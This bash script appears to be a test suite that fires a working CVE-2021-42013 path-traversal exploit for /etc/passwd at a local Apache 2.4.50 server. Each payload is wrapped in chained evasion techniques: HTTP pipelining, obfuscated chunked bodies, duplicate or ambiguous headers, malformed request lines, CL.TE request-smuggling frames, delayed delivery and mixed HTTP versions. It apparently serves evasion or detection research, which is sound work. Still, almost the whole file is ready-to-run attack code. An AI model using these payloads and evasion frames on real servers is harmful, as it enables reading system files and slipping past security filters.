#!/bin/bash
# CHAINED EVASION APPLICATION — strict suite.
#
# Chains together the evasion techniques developed in every previous folder and
# fires them at the SAME vulnerable Apache 2.4.50 (CVE-2021-42013) traversal
# target over one TCP connection. Each category takes a technique from a source
# folder and layers it ON TOP of the base pipelining carrier so multiple
# evasions fire per case. Verification detects a /etc/passwd leak.
set -u
DIR=test_chain
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
LARGE=$(head -c 2000 < /dev/zero | tr '\0' 'A')
REQ="$DIR/_req"

# --- request-line builders (each emits one raw request) ---
g11()      { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
gclose()   { printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$1" "$PORT"; }
g10()      { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$1" "$PORT"; }
g10k()     { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g12()      { printf 'GET %s HTTP/1.2\r\nHost: localhost:%s\r\n\r\n' "$1" "$PORT"; }
g_nover()  { printf 'GET %s\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$1" "$PORT"; }
g_abs()    { printf 'GET http://localhost:%s%s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT" "$1" "$PORT"; }
# chunked_mal <te-header> <body-framing> — POST to the traversal with an
# obfuscated chunked body, keep-alive so the pipeline continues around it.
chunked_mal() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\n%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" "$1"; printf '%s' "$2"; }
# post_clte <connection> — CL.TE smuggling frame (Apache honors TE, answers
# Connection: close). post_te_ka is the TE-only frame that keeps the pipeline.
post_clte() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: %s\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT" "$1"; }
post_te_ka() { printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\n' "$TARGET" "$PORT"; }

echo "== 1. Base Pipelining Carrier (from Basic HTTP Pipelining Evasion) =="
: > "$REQ"; build_req "$REQ" GET /; build_req "$REQ" GET /; build_req "$REQ" GET /
pipe_case c1_clean_only "$REQ" no
: > "$REQ"; build_req "$REQ" GET /; build_req "$REQ" GET "$TARGET"
pipe_case c1_clean_mal "$REQ" yes
: > "$REQ"; for i in 1 2 3; do build_req "$REQ" GET /; done; build_req "$REQ" GET "$TARGET"
pipe_case c1_three_clean_mal "$REQ" yes
: > "$REQ"; build_req "$REQ" GET /; build_req "$REQ" POST "$TARGET" ABCD; build_req "$REQ" GET /
pipe_case c1_mal_cl_body_mid "$REQ" yes
: > "$REQ"; build_req "$REQ" POST / "$LARGE"; build_req "$REQ" GET "$TARGET"
pipe_case c1_large_then_mal "$REQ" yes

echo "== 2. Chained: Pipelining + Chunked Transfer-Encoding Abuse (from Chunked Transfer Encoding Abuse) =="
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'4;ext=1\r\nABCD\r\n0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case c2_chunked_ext_mid "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: CHUNKED' $'0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case c2_chunked_te_upper "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'1\r\nA\r\n1\r\nB\r\n1\r\nC\r\n1\r\nD\r\n0\r\n\r\n' >> "$REQ"; g11 / >> "$REQ"
pipe_case c2_chunked_single_bytes "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; chunked_mal 'Transfer-Encoding: chunked' $'0\r\nX-Trailer: v\r\n\r\n' >> "$REQ"
pipe_case c2_chunked_trailer_last "$REQ" yes

echo "== 3. Chained: Pipelining + Header Ambiguity (from HTTP Header Ambiguity & Parsing Evasion) =="
: > "$REQ"; g11 / >> "$REQ"
printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c3_dup_connection "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"
printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\ncontent-length: 0\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c3_header_case_cl_lower "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"
printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection:  keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c3_value_whitespace "$REQ" yes
: > "$REQ"; printf 'GET / HTTP/1.1\r\nHost: a\r\nHost: b\r\nConnection: keep-alive\r\n\r\n' >> "$REQ"; g11 "$TARGET" >> "$REQ"
pipe_case c3_dup_host_drops "$REQ" no

echo "== 4. Chained: Pipelining + Method/Request-Line Evasion (from HTTP Method & Request Line Evasion) =="
: > "$REQ"; g11 / >> "$REQ"; g10 "$TARGET" >> "$REQ"
pipe_case c4_ver_1_0 "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; printf 'GET %s HTTP/9.9\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c4_ver_9_9 "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; g_nover "$TARGET" >> "$REQ"
pipe_case c4_ver_missing "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; printf 'GET %s?x=1 HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c4_query_target "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; printf 'GET %s HTTX/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT" >> "$REQ"
pipe_case c4_bad_version_drops "$REQ" no

echo "== 5. Chained: Pipelining + Request-Smuggling Frames (from Pipelining Combined with Request Smuggling) =="
: > "$REQ"; g11 / >> "$REQ"; post_clte close >> "$REQ"
pipe_case c5_clte_pipelined "$REQ" yes
: > "$REQ"; post_clte close >> "$REQ"; gclose / >> "$REQ"
pipe_case c5_smuggled_then_clean "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; post_te_ka >> "$REQ"; g11 /icons/ >> "$REQ"
pipe_case c5_te_keepalive_mid "$REQ" yes
c5_stream() {
    g11 /
    printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"
    sleep 1
    printf '0\r\n\r\n'
}
stream_case c5_delayed_smuggle yes c5_stream
: > "$REQ"; g11 / >> "$REQ"
printf 'POST / HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: 0\r\nContent-Length: 4\r\nConnection: keep-alive\r\n\r\n' "$PORT" >> "$REQ"
g11 / >> "$REQ"
pipe_case c5_cl_cl_reject "$REQ" no

echo "== 6. Chained: Pipelining + Incomplete/Delayed Delivery (from Pipelining with Incomplete or Delayed Requests) =="
HDR=$'GET / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n'
slow_case c6_slow_headers "$HDR" 0.05 yes
c6_delay() {
    printf 'GET %s HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close' "$TARGET" "$PORT"
    sleep 3
    printf '\r\n\r\n'
}
stream_case c6_delayed_crlf yes c6_delay
: > "$REQ"; g11 "$TARGET" >> "$REQ"; printf 'GET / HTTP/1.1\r\nHost: loca' >> "$REQ"
pipe_case c6_mal_then_incomplete "$REQ" yes

echo "== 7. Chained: Pipelining + Malformed First Request (from Pipelining with Malformed First Request) =="
pipe_mal_case c7_put_then_mal      $'PUT / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes
pipe_mal_case c7_options_then_mal  $'OPTIONS / HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes
pipe_mal_case c7_ver_9_9_then_mal  $'GET / HTTP/9.9\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' yes
pipe_mal_case c7_bad_line_then_mal $'GET/ HTTP/1.1\r\nHost: localhost:8080\r\nConnection: keep-alive\r\n\r\n' no

echo "== 8. Chained: Pipelining + Mixed HTTP Versions (from Pipelining with Mixed HTTP Versions) =="
: > "$REQ"; g11 / >> "$REQ"; g10 "$TARGET" >> "$REQ"
pipe_case c8_11_then_10_mal "$REQ" yes
: > "$REQ"; g10k / >> "$REQ"; g11 "$TARGET" >> "$REQ"
pipe_case c8_10_ka_then_11_mal "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; g12 "$TARGET" >> "$REQ"; g11 / >> "$REQ"
pipe_case c8_12_invalid_mid "$REQ" yes
: > "$REQ"; g11 / >> "$REQ"; g10k / >> "$REQ"; g11 "$TARGET" >> "$REQ"; g10k / >> "$REQ"; g11 / >> "$REQ"
pipe_case c8_alternating_mixed "$REQ" yes

rm -f "$REQ"
finish